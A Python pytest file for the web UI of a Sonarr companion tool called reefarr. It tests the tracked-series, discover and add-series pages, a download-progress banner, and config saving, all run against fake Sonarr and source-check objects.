"""The tracked-series / discover / add-series web UI.

Config and Sonarr get swapped for fakes the same way test_cli.py does it —
monkeypatch the names imported into reefarr.web, not the originals — so
these tests never touch a real Sonarr or rely on the stubbed `yaml` module
(which always returns {}, see conftest.py). add_series_entry() itself is
*not* faked: it's cheap, pure file I/O, and the whole point of these tests
is proving the save path actually lands bytes on disk correctly. Likewise
StatusStore is real, not faked — tests write to it directly with the same
API runner.py uses, then check the tracked-series page reads it back.
"""

from __future__ import annotations

import datetime as dt
import json
import re
import types
import urllib.parse

import pytest
import yaml  # the suite's stub of it: see conftest.py
from flask.testing import FlaskClient

from reefarr import credentials, cutoffcache, runrequest
from reefarr import web as web_module
from reefarr.config import (FallbackSpec, ManageSpec, NotifySpec, ProviderSpec, SeriesSpec, SplitSpec,
                                SourceSpec, VerifySpec)
from reefarr.sources import REGISTRY
from reefarr.sources.base import Verdict
from reefarr.statuscache import StatusStore

_CONFIG_YML = """\
sonarr:
  url: http://sonarr.invalid

series:
  - tvdb_id: 1
    sources:
      - type: iview
        show: already-configured
"""


class _FakeSonarr:
    """Stands in for Sonarr — series list is set per-test on the class, like
    conftest.py's _FakeYoutubeDL.queue."""

    series: list[dict] = []
    progress_by_series_id: dict = {}
    cutoff_unmet_by_series_id: dict = {}
    episodes_by_series_id: dict = {}

    def __init__(self, url, api_key):
        pass

    def all_series(self) -> list[dict]:
        return type(self).series

    def series_by_tvdb(self, tvdb_id: int) -> dict | None:
        return next((s for s in type(self).series if s["tvdbId"] == tvdb_id), None)

    def episodes(self, series_id: int) -> list:
        """Every episode of one series, which is what the manual-grab page ranks
        and what the loop looks the chosen one up in. Keyed by Sonarr's own id,
        like progress_by_series_id above."""
        return type(self).episodes_by_series_id.get(series_id, [])

    def progress(self, series_id: int, seasons=None, seasons_from=None, ignore_air_date=False, ended=False) -> dict:
        return type(self).progress_by_series_id.get(
            series_id, {"present": 0, "missing": 0, "total": 0}
        )

    def progress_many(self, jobs, workers: int = 8) -> dict:
        """The real one overlaps these in a thread pool; this one doesn't need
        to. Answered through progress() above so a test setting one series'
        counts gets the same answer either way round."""
        return {sid: self.progress(sid, *scope) for sid, *scope in jobs}

    def cutoff_unmet_counts(self) -> dict:
        return type(self).cutoff_unmet_by_series_id


class _FakeCheck:
    """Stands in for validate.check_source, which would otherwise put a real
    listing request behind every save in these tests.

    Set `queue` to force verdicts (one per source, in order); anything left
    unqueued comes back fine. `calls` records what was asked, which is how the
    "checked at the limit it will actually run with" behaviour gets asserted.
    """

    queue: list = []
    calls: list = []

    def __call__(self, spec_type, options, limit=40, expect=None,
                 credentials_file=None, ytdl_defaults=None, probes=None, min_duration=None,
                 deadline=None):
        type(self).calls.append({"type": spec_type, "options": options, "limit": limit,
                                 "expect": expect, "credentials_file": credentials_file,
                                 "ytdl_defaults": ytdl_defaults, "probes": probes,
                                 "min_duration": min_duration, "deadline": deadline})
        if type(self).queue:
            return type(self).queue.pop(0)
        return Verdict(ok=True, usable=True, summary=f"{spec_type}: listed 10 video(s)",
                       titles=[f"{expect or 'Thing'} | S1E{i}" for i in range(1, 11)],
                       counted=10, mentions=10)


def _result(status="grabbed", season=1, number=1, episode_title="ep", detail="", strategy="", release="",
            requeued=False):
    """A stand-in for runner.Result — StatusStore.record() only needs the
    attributes, not the real dataclass."""
    return types.SimpleNamespace(
        season=season, number=number, episode_title=episode_title,
        status=status, strategy=strategy, detail=detail, release=release, requeued=requeued,
    )


class _BrowserClient(FlaskClient):
    """A browser puts Content-Length: 0 on a POST with nothing in it (a button with no
    fields, a form with every box unticked). werkzeug's client leaves the header off,
    and create_app refuses a POST that doesn't say how long it is, so a test of an
    empty form says so the way the browser does. A chunked one is left alone."""

    def run_wsgi_app(self, environ, buffered=False):
        if (environ["REQUEST_METHOD"] == "POST" and not environ.get("CONTENT_LENGTH")
                and not environ.get("HTTP_TRANSFER_ENCODING")):
            environ["CONTENT_LENGTH"] = "0"
        return super().run_wsgi_app(environ, buffered)


def said_at(client, page: str, **said) -> str:
    """The address a route redirects to when it has something for `page` to say (web/banners.py): the
    page draws nothing it didn't seal, so a test of a banner asks for one the way a route does."""
    sealed = client.application.extensions["reefarr_banners"].seal(**said)
    return f"{page}?{urllib.parse.urlencode(sealed)}"


@pytest.fixture
def web_client(tmp_path, monkeypatch):
    config_path = tmp_path / "config.yml"
    config_path.write_text(_CONFIG_YML, encoding="utf-8")
    status_path = tmp_path / "status.json"

    # a dev box may genuinely have these set, and an ambient login would make
    # the source-type gating tests below pass for the wrong reason
    for service_vars in credentials.ENV_VARS.values():
        for var in service_vars:
            monkeypatch.delenv(var, raising=False)

    _FakeSonarr.series = []
    _FakeSonarr.progress_by_series_id = {}
    _FakeSonarr.cutoff_unmet_by_series_id = {}
    _FakeSonarr.episodes_by_series_id = {}
    _FakeCheck.queue = []
    _FakeCheck.calls = []

    fake_cfg = types.SimpleNamespace(
        dns_fallback=[], sonarr_url="http://sonarr.invalid",
        sonarr_api_key="key",
        # a real Config defaults both of these; a SimpleNamespace has no
        # dataclass defaults, so without them every /manage request in this file
        # and in test_manage_season.py is an AttributeError. Unset is the
        # shipped state, so unset is what the fixture serves.
        sonarr_web_url="",
        sonarr_web_url_refused="",
        series=[SeriesSpec(tvdb_id=1, sources=[SourceSpec(type="iview", options={"show": "already-configured"})])],
        catalogue_limit=40,
        # the two extras the Settings page can now tick, as they ship: off
        validate_playability=False,
        notify=NotifySpec(),
        max_per_run=20,          # the global budget, shown beside the per-provider one
        ytdl_format="bv*+ba/b",  # the placeholder on the per-source format field
        credentials_file=tmp_path / "credentials.json",
        providers={},
        provider=lambda name: ProviderSpec(),
        status_cache=status_path,
        # what the fetch loop last worked out about quality cutoffs. The web
        # container only reads this file — see cutoffcache.py and _cutoff_cache
        # below — so a test that wants a Cutoff Unmet column writes one.
        cutoff_cache=tmp_path / "cutoff.json",
        progress_file=tmp_path / "progress.json",
        schedule_file=tmp_path / "schedule.json",
        request_file=tmp_path / "requests.json",
        # a pasted URL waiting for the fetch loop, and the last few results.
        # A SimpleNamespace carries no dataclass default, so without this every
        # page that draws the rail is an AttributeError — see manualgrab.py.
        manual_file=tmp_path / "manual.json",
        manage=ManageSpec(state_file=tmp_path / "manage.json"),
        # the quality fallback, as it ships (off), and its file, which nothing has written
        fallback=FallbackSpec(),
        fallback_file=tmp_path / "fallback.json",
        # the episode splitter, as it ships (off), and its file, which nothing has written
        split=SplitSpec(),
        split_file=tmp_path / "split.json",
        # episode verification, as it ships (off), and its file, which nothing has written
        verify=VerifySpec(),
        verify_file=tmp_path / "verify.json",
    )
    monkeypatch.setattr(web_module, "Config", types.SimpleNamespace(load=lambda path: fake_cfg))
    monkeypatch.setattr(web_module, "Sonarr", _FakeSonarr)
    monkeypatch.setattr(web_module, "check_source", _FakeCheck())

    app = web_module.create_app(str(config_path))
    app.testing = True
    app.test_client_class = _BrowserClient
    return app.test_client(), config_path, status_path


# ── GET / (tracked series) ───────────────────────────────────────────────


def test_index_lists_configured_series(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert "Already Configured" in body


def test_index_shows_files_stuck_in_staging(web_client):
    # a leftover the sweep couldn't hand over may belong to no series any more —
    # without this note it would only ever be in the fetch loop's log
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    status_path.write_text(json.dumps({"_staging": {"checked": "2026-09-19T10:00:00+00:00", "stuck": [
        {"file": "Tom Scott - S2026E25 [WEBDL-2160p][Opus][AV1]-youtube.mkv",
         "detail": "Sonarr says: Not an upgrade for existing episode file(s)"},
    ]}}), encoding="utf-8")

    body = client.get("/").get_data(as_text=True)

    note = body.split('class="note staging-stuck"')[1].split("</div></div>")[0]
    # one row per stuck file, and the count said over them is that one
    assert note.count('<div class="problem">') == 1
    assert re.search(r"<p>\s*1\b", note)
    assert "S2026E25" in note and "Not an upgrade" in note


def test_index_has_no_staging_note_when_nothing_is_stuck(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    resp = client.get("/")
    assert resp.status_code == 200
    assert 'class="note staging-stuck"' not in resp.get_data(as_text=True)


def test_index_shows_missing_count_from_sonarr(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _FakeSonarr.progress_by_series_id = {7: {"present": 8, "missing": 2, "total": 10}}

    resp = client.get("/")

    assert resp.status_code == 200
    assert ">2<" in resp.get_data(as_text=True)


def test_index_shows_how_much_of_a_show_is_on_disk(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _FakeSonarr.progress_by_series_id = {7: {"present": 38, "missing": 262, "total": 300}}

    body = client.get("/").get_data(as_text=True)

    assert "38 / 300" in body
    assert "width: 13%" in body  # 38/300, rounded


def _flags(body: str) -> int:
    """How many warning lines the tracked rows' title cells carry (gone from
    Sonarr, unmonitored there): what a row says about its series, not its run."""
    return body.count('<div class="why warn-text">')


def _flag_said(body: str) -> str:
    """What the first of those lines says."""
    return re.search(r'<div class="why warn-text">.*?<span class="txt">(.*?)</span>', body, re.S).group(1)


def test_a_series_sonarr_has_and_monitors_carries_no_flag(web_client):
    """The control for the two below: the flag is the state, not the row."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    assert _flags(client.get("/").get_data(as_text=True)) == 0


def test_index_flags_a_configured_series_no_longer_in_sonarr(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = []

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert _flags(body) == 1
    assert 'action="/run/1"' not in body  # nothing in Sonarr to run


def test_index_flags_an_unmonitored_series(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": False}]

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert _flags(body) == 1
    assert 'action="/run/1"' in body  # still in Sonarr
    _FakeSonarr.series = []
    gone = client.get("/").get_data(as_text=True)
    assert _flag_said(body) != _flag_said(gone), "unmonitored and gone are said differently"


def _status_cell(body: str) -> str:
    """The first tracked row's Status cell: the one whose words sit in a
    `.say` block."""
    return re.search(r'<td data-label="[^"]*">\s*<div class="say">(.*?)</div>\s*</td>',
                     body, re.S).group(1)


def test_index_shows_no_run_yet_before_any_status_is_recorded(web_client):
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    before = _status_cell(client.get("/").get_data(as_text=True))
    store = StatusStore(status_path)
    store.record(1, [_result(status="failed", detail="download failed")])
    store.save()
    after = _status_cell(client.get("/").get_data(as_text=True))

    # the unknown mark stands in for a run, and goes once there has been one
    assert "#i-help" in before
    assert "#i-help" not in after


def _said_count(cell: str, icon: str) -> list[int]:
    """The numbers a status cell says beside each mark of one kind."""
    return [int(n) for n in re.findall(rf'#i-{icon}"></use></svg>(\d+)', cell)]


def test_index_shows_last_run_status_and_problems(web_client):
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    store = StatusStore(status_path)
    store.record(1, [
        _result(status="grabbed"),
        _result(status="failed", detail="download failed"),
    ])
    store.save()

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    cell = _status_cell(body)
    # the latest run's own grab is an import, counted under the tick (index.html's
    # `landed`), and the failure under the cross
    assert _said_count(cell, "check") == [1]
    assert _said_count(cell, "x") == [1]
    assert "download failed" in body


def test_index_groups_problems_by_season_when_more_than_one_is_present(web_client):
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    store = StatusStore(status_path)
    store.record(1, [
        _result(status="rejected", season=2025, number=1, episode_title="Old Ep"),
        _result(status="rejected", season=2026, number=1, episode_title="New Ep"),
        _result(status="rejected", season=2026, number=2, episode_title="Newer Ep"),
    ])
    store.save()

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    # the newest season's first is said on the row, and the rest are newest season
    # first, each behind its own <details> — not one flat dump
    more = re.search(r'<details class="more">\s*<summary>(.*?)</summary>', body, re.S)
    assert body.index("New Ep") < more.start()
    assert re.findall(r"\d+", _reads(more.group(1))) == ["2"]
    seasons = [re.findall(r"\d+", _reads(s)) for s in
               re.findall(r'<details class="season">\s*<summary>(.*?)</summary>', body, re.S)]
    assert seasons == [["2026", "1"], ["2025", "1"]]
    assert "Newer Ep" in body and "Old Ep" in body


def test_index_skips_the_redundant_season_header_when_only_one_season_has_problems(web_client):
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    store = StatusStore(status_path)
    store.record(1, [
        _result(status="rejected", season=2026, number=1, episode_title="Ep 1"),
        _result(status="rejected", season=2026, number=2, episode_title="Ep 2"),
    ])
    store.save()

    resp = client.get("/")
    body = resp.get_data(as_text=True)

    assert '<details class="season">' not in body  # one season isn't worth its own collapsible header
    assert '<details class="more">' in body, "precondition: the rest are behind a pile"
    assert "Ep 1" in body and "Ep 2" in body


def test_index_does_not_file_missing_episodes_under_problems(web_client):
    """A show with 260 episodes nobody has uploaded has 260 outstanding
    episodes and zero problems. Saying otherwise makes the word useless."""
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    store = StatusStore(status_path)
    store.record(1, [
        _result(status="no-match", season=2026, number=1, episode_title="Nobody Has It"),
        _result(status="rejected", season=2026, number=2, episode_title="Too Short"),
    ])
    store.save()

    body = _rendered(client.get("/").get_data(as_text=True))

    # the one problem is said on the row, with nothing more behind it
    assert _said_count(_status_cell(body), "x") == [1]
    assert "Too Short" in re.search(r'<div class="why">(.*?)</div>', body, re.S).group(1)
    assert '<details class="more">' not in body
    # both are still listed — hiding them is how the xkcd source bug stayed hidden
    assert "Nobody Has It" in body and "Too Short" in body


def test_index_shows_skip_reason_instead_of_counts(web_client):
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": False}]

    store = StatusStore(status_path)
    store.record(1, [], skip_reason="Unmonitored in sonarr")
    store.save()

    resp = client.get("/")

    assert "Unmonitored in sonarr" in resp.get_data(as_text=True)


# ── the "downloading now" banner ─────────────────────────────────────────


def _rendered(body: str) -> str:
    """Server-rendered HTML only.

    The poller script builds the same banner markup client-side, so a plain
    substring check against the whole page finds "Downloading now" in the
    JavaScript whether or not anything is downloading.
    """
    return body.split("<script>")[0]


def _strip(body: str) -> tuple[str, str]:
    """The status strip's two halves, server-rendered: what the loop is doing
    (left) and when it runs next (the `.right` span, which holds no <div>)."""
    start = body.index('id="strip">')
    right = body.index('<span class="right">', start)
    return body[start:right], body[right:body.index("</div>", right)]


def _strip_state(body: str) -> str:
    """The strip's state span: its classes and its mark say which state it is."""
    left, _ = _strip(body)
    return re.search(r'<span class="state[^"]*">.*?</span>', left, re.S).group(0)


def _write_progress(path, **overrides):
    import datetime as dt
    import json
    snapshot = {
        "updated": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds"),
        "state": "downloading",
        "budget_remaining": 12,
        "current": {
            "series": "Planet America", "tvdb_id": 256949, "ident": "S2026E23",
            "episode_title": "Socialist States of America?", "release": "rel",
            "percent": 43.2, "downloaded_bytes": 1, "total_bytes": 2, "speed": None, "eta": None,
        },
        "completed": [],
    }
    snapshot.update(overrides)
    path.write_text(json.dumps(snapshot), encoding="utf-8")


def test_index_shows_what_is_downloading_right_now(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_progress(tmp_path / "progress.json")

    body = _rendered(client.get("/").get_data(as_text=True))
    left, _ = _strip(body)

    assert 'class="state live"' in _strip_state(body) and "#i-down" in _strip_state(body)
    assert "Planet America" in left
    assert "S2026E23" in left
    assert "width: 43.2%" in left
    assert re.search(r"\b12\b", left.split("43.2%")[-1]), "the budget left in this run"


def test_index_says_a_cycle_is_working_even_with_nothing_downloading(web_client, tmp_path):
    """Most of a run lists, probes and matches. A page that only lights up for
    bytes in flight looks the same during all of that as one whose fetch loop
    has died."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_progress(tmp_path / "progress.json", state="running", current=None,
                    series="The Inbestigators", stage="Listing iview")

    body = _rendered(client.get("/").get_data(as_text=True))
    left, _ = _strip(body)
    state = _strip_state(body)

    assert 'class="state live"' in state and "#i-play" in state
    assert "#i-down" not in state
    assert "The Inbestigators" in left
    assert "Listing iview" in left


def test_a_running_cycle_gets_no_progress_bar(web_client, tmp_path):
    """There's nothing to measure a probe sweep against, and a bar that isn't
    measuring anything is a lie that moves."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_progress(tmp_path / "progress.json", state="running", current=None,
                    series="Tom Scott", stage="probing 12/25")

    strip = _rendered(client.get("/").get_data(as_text=True)).split('id="strip"')[1].split("</div>")[0]

    assert "meter" not in strip


def test_index_says_nothing_when_the_loop_is_idle(web_client, tmp_path):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _write_progress(tmp_path / "progress.json", state="idle", current=None)

    assert "#i-down" not in _strip_state(_rendered(client.get("/").get_data(as_text=True)))


def test_a_snapshot_that_stopped_updating_is_not_believed(web_client, tmp_path):
    """The fetch loop can be killed mid-download; the file it leaves behind would
    otherwise claim to be downloading forever."""
    import datetime as dt
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    old = dt.datetime.now(dt.timezone.utc) - dt.timedelta(hours=3)
    _write_progress(tmp_path / "progress.json", updated=old.isoformat(timespec="seconds"))

    assert "#i-down" not in _strip_state(_rendered(client.get("/").get_data(as_text=True)))


def test_index_survives_no_progress_file_at_all(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]

    resp = client.get("/")

    assert resp.status_code == 200
    assert "#i-down" not in _strip_state(_rendered(resp.get_data(as_text=True)))


def test_progress_json_serves_the_live_snapshot(web_client, tmp_path):
    client, _, _ = web_client
    _write_progress(tmp_path / "progress.json")

    payload = client.get("/progress.json").get_json()

    assert payload["state"] == "downloading"
    assert payload["current"]["ident"] == "S2026E23"


def test_progress_json_reports_idle_rather_than_a_stale_download(web_client, tmp_path):
    import datetime as dt
    client, _, _ = web_client
    old = dt.datetime.now(dt.timezone.utc) - dt.timedelta(hours=3)
    _write_progress(tmp_path / "progress.json", updated=old.isoformat(timespec="seconds"))

    assert client.get("/progress.json").get_json() == {"state": "idle"}


# ── GET /discover ────────────────────────────────────────────────────────


def test_discover_lists_missing_series_only(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [
        {"tvdbId": 1, "title": "Already Configured", "monitored": True},
        {"tvdbId": 2, "title": "Missing Show", "monitored": True},
    ]

    resp = client.get("/discover")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert "Missing Show" in body
    assert "Already Configured" not in body


def test_discover_links_the_tvdb_id_to_its_entry(web_client):
    """The TVDB column means the same thing on both pages that draw one: the
    series' entry, linked.

    It was the numeric id as dead mono text, which made this the only TVDB
    column on the site that didn't go anywhere — and the same <th>TVDB</th> one
    click away on Manage shows is a link to the entry. Two readings of one
    header, and this is the one that had to move.

    The dereferrer, the same builder the other page's cell uses (tvdb_url), so
    a change to the URL shape can't leave the two pages pointing at different
    hosts.
    """
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 296404, "title": "Missing Show", "monitored": True}]

    body = " ".join(client.get("/discover").get_data(as_text=True).split())

    assert 'href="https://thetvdb.com/dereferrer/series/296404"' in body
    assert ">296404<" in body  # the id is still the text: it's what config.yml and --tvdb take


def test_discover_leaves_the_tvdb_column_as_text_where_there_is_no_id(web_client):
    """Never /dereferrer/series/None. Sonarr's own filter means every row here
    has a tvdbId today, so this pins the branch rather than a case in the wild
    — the same guard, and the same reason for it, as the Manage shows cell."""
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 0, "title": "Missing Show", "monitored": True}]

    body = " ".join(client.get("/discover").get_data(as_text=True).split())

    assert "Missing Show" in body, "precondition: the row is on the page to be unlinked"
    assert "dereferrer/series/0" not in body
    assert "dereferrer/series/None" not in body


def test_discover_handles_nothing_missing(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    resp = client.get("/discover")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    # the empty state, and no list (or filter over one) with nothing in it
    assert '<div class="empty">' in body
    assert '<table class="narrow">' not in body
    assert 'name="q"' not in body


# ── GET /series/<id> ────────────────────────────────────────────────────


def test_add_series_form_shows_for_a_missing_series(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    resp = client.get("/series/2")

    assert resp.status_code == 200
    assert "Missing Show" in resp.get_data(as_text=True)


def test_add_series_form_404s_for_a_tvdb_id_sonarr_does_not_know(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = []

    resp = client.get("/series/999")

    assert resp.status_code == 404


def test_add_series_form_redirects_when_already_configured(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    resp = client.get("/series/1", follow_redirects=False)

    assert resp.status_code == 302
    assert "already=" in resp.headers["Location"]


# ── POST /series/<id> ───────────────────────────────────────────────────


def test_post_saves_a_single_iview_source(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    resp = client.post("/series/2", data={"s1_type": "iview", "s1_value": "missing-show-slug"})

    assert resp.status_code == 302
    assert "added=" in resp.headers["Location"]
    text = config_path.read_text(encoding="utf-8")
    assert "tvdb_id: 2" in text
    assert "missing-show-slug" in text
    assert "already-configured" in text  # original entry untouched


def test_post_saves_a_second_youtube_source_when_enabled(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 3, "title": "Multi Source Show", "monitored": True}]

    resp = client.post("/series/3", data={
        "s1_type": "iview",
        "s1_value": "multi-source-show",
        "s2_enabled": "1",
        "s2_type": "youtube",
        "s2_value": "https://www.youtube.com/@example/search?query=x",
        "s2_label": "channel-search",
        "s2_title_strip": " | Multi Source Show",
        "s2_catalogue_limit": "500",
        "s2_catalogue_ttl_hours": "24",
    })

    assert resp.status_code == 302
    text = config_path.read_text(encoding="utf-8")
    assert "channel-search" in text
    assert "catalogue_limit: 500" in text
    assert "catalogue_ttl_hours: 24" in text


def _entry_in(config_path, tvdb_id):
    import ruamel.yaml
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    return next(s for s in doc["series"] if s["tvdb_id"] == tvdb_id)


def test_post_skips_a_blank_source_row(web_client):
    """A blank address is the only signal a row was left alone — the <select>
    preselects a type, so there's no such thing as an untouched type field."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 4, "title": "Single Source Show", "monitored": True}]

    client.post("/series/4", data={
        "source_count": "3",
        "s1_type": "iview",
        "s1_value": "single-source-show",
        "s2_type": "youtube",
        "s2_value": "",
        "s3_type": "youtube",
        "s3_value": "",
    })

    assert len(_entry_in(config_path, 4)["sources"]) == 1


def test_post_keeps_every_filled_row(web_client):
    """Planet America has three sources. A form that only read two would drop
    the third on the next save, silently."""
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 5, "title": "Three Source Show", "monitored": True}]

    resp = client.post("/series/5", data={
        "source_count": "3",
        "s1_type": "iview", "s1_value": "three-source-show",
        "s2_type": "youtube", "s2_value": "https://www.youtube.com/playlist?list=x",
        "s3_type": "youtube", "s3_value": "https://www.youtube.com/@ch/search?query=y",
        "s3_label": "channel-search",
        "s3_catalogue_limit": "500",
    })

    assert resp.status_code == 302
    sources = _entry_in(config_path, 5)["sources"]
    assert len(sources) == 3
    assert sources[2]["label"] == "channel-search"
    assert sources[2]["catalogue_limit"] == 500


def test_post_with_blank_source_value_is_rejected_and_does_not_write(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]
    original = config_path.read_text(encoding="utf-8")

    resp = client.post("/series/2", data={"s1_type": "iview", "s1_value": ""})

    assert resp.status_code == 400
    assert _error(resp.get_data(as_text=True)), "said as the form's error"
    assert config_path.read_text(encoding="utf-8") == original


def test_post_404s_for_a_tvdb_id_sonarr_does_not_know(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = []

    resp = client.post("/series/999", data={"s1_type": "iview", "s1_value": "x"})

    assert resp.status_code == 404


def test_post_duplicate_tvdb_id_is_rejected_not_a_500(web_client):
    client, _, _ = web_client
    # sonarr knows about tvdb 1, and config.yml (per the fixture) already has
    # an entry for it — a direct POST here (bypassing the GET redirect) must
    # not corrupt the file with a second entry for the same series
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True}]

    resp = client.post("/series/1", data={"s1_type": "iview", "s1_value": "whatever"})

    assert resp.status_code == 400


# ── _summarize (pure logic, no Flask needed) ──────────────────────────────


def test_summarize_returns_none_for_a_series_never_run():
    assert web_module._summarize(None) is None


def _state(*results):
    return {
        "last_run": "2026-09-04T12:00:00+00:00",
        "skip_reason": None,
        "results": [
            {"season": season, "number": number, "episode_title": title, "status": status,
             "strategy": "", "detail": "", "release": ""}
            for status, season, number, title in results
        ],
    }


def test_summarize_groups_problems_by_season_newest_first():
    summary = web_module._summarize(_state(
        ("grabbed", 1, 1, "a"),
        ("rejected", 2025, 1, "b"),
        ("failed", 2026, 1, "c"),
        ("parse-mismatch", 2026, 2, "d"),
    ))

    assert summary["counts"] == {"grabbed": 1, "rejected": 1, "failed": 1, "parse-mismatch": 1}
    assert summary["problem_count"] == 3  # grabbed doesn't count as a problem
    seasons = [g["season"] for g in summary["problem_seasons"]]
    assert seasons == [2026, 2025]  # newest first
    assert len(summary["problem_seasons"][0]["rows"]) == 2


def test_summarize_does_not_call_an_episode_nobody_uploaded_a_problem():
    """The steady state of a backfill is hundreds of no-matches. Counting those
    as problems buries the handful of rows that actually want a human."""
    summary = web_module._summarize(_state(
        ("no-match", 2026, 1, "nobody has it"),
        ("budget", 2026, 2, "found it, ran out of budget"),
        ("failed", 2026, 3, "download died"),
    ))

    assert summary["problem_count"] == 1
    assert summary["problem_seasons"][0]["rows"][0]["episode_title"] == "download died"
    # still listed, just not as a fault
    assert summary["waiting_count"] == 2


def test_summarize_counts_every_status_regardless_of_which_pile_it_lands_in():
    summary = web_module._summarize(_state(
        ("grabbed", 1, 1, "a"), ("no-match", 1, 2, "b"), ("failed", 1, 3, "c"),
    ))

    assert summary["counts"] == {"grabbed": 1, "no-match": 1, "failed": 1}


# ── _entry_from_form / _parse_source (pure logic, no Flask needed) ────────


def test_entry_from_form_omits_blank_optional_fields():
    entry = web_module._entry_from_form(42, {"s1_type": "iview", "s1_value": "slug"})

    assert entry == {"tvdb_id": 42, "sources": [{"type": "iview", "show": "slug"}]}


def test_entry_from_form_parses_seasons_and_min_duration():
    entry = web_module._entry_from_form(1, {
        "s1_type": "youtube", "s1_value": "https://y/x",
        "seasons": "2025, 2026", "min_duration": "300",
    })

    assert entry["seasons"] == [2025, 2026]
    assert entry["min_duration"] == 300


def test_entry_from_form_writes_the_air_date_check_only_when_asked():
    """Off is the default, so an explicit false in every entry would be a line of
    config.yml saying nothing — and an unchecked box posts nothing, which is the
    same statement."""
    base = {"s1_type": "iview", "s1_value": "bluey"}

    assert "check_air_date" not in web_module._entry_from_form(1, base)
    assert web_module._entry_from_form(1, {**base, "check_air_date": "1"})["check_air_date"] is True


def test_the_air_date_check_survives_a_round_trip_through_the_edit_form():
    """_form_from_entry is the inverse of _entry_from_form, and anything it
    doesn't carry across is a setting the next save silently drops."""
    entry = {"tvdb_id": 1, "check_air_date": True,
             "sources": [{"type": "iview", "show": "bluey"}]}

    form = web_module._form_from_entry(entry)
    assert form["check_air_date"] == "1"
    assert web_module._entry_from_form(1, form)["check_air_date"] is True


def test_a_series_not_checking_dates_round_trips_as_not_checking():
    entry = {"tvdb_id": 1, "sources": [{"type": "iview", "show": "bluey"}]}

    form = web_module._form_from_entry(entry)
    assert "check_air_date" not in form
    assert "check_air_date" not in web_module._entry_from_form(1, form)


def test_entry_from_form_rejects_non_numeric_seasons():
    with pytest.raises(ValueError):
        web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x", "seasons": "not-a-number"})
    # the same form with a number in it is accepted, so the refusal is the seasons
    assert web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x",
                                           "seasons": "2026"})["seasons"] == [2026]


def test_entry_from_form_rejects_unknown_source_type():
    with pytest.raises(ValueError, match="bogus"):
        web_module._entry_from_form(1, {"s1_type": "bogus", "s1_value": "x"})


def test_entry_from_form_rejects_a_completely_blank_primary_source():
    with pytest.raises(ValueError):
        web_module._entry_from_form(1, {})


# ── CLI wiring: `reefarr web` ───────────────────────────────────────────


